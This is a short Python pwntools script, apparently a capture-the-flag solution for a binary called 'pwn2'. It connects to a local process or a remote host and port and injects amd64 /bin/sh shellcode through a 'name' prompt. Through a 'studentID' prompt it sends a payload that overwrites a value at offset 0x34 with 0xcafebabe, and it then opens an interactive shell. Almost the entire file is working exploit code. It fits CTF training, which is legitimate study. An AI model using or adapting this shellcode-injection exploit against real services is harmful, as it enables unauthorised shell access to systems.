from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./pwn2"
exe = ELF(_path)
context.arch = 'amd64'

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    return p64(_data, endian = 'little')

chall = conn()

def check():
    chall.interactive()
    exit()

def main():
    payload = flat({0x34 : p(0xcafebabe)})
    shellcode = asm(shellcraft.sh(), arch = 'amd64', os = 'linux')
    print(shellcode)
    chall.sendlineafter(b'name:', shellcode)
    chall.sendlineafter(b'studentID: ', payload)
    check()

if __name__ == "__main__":
    main()
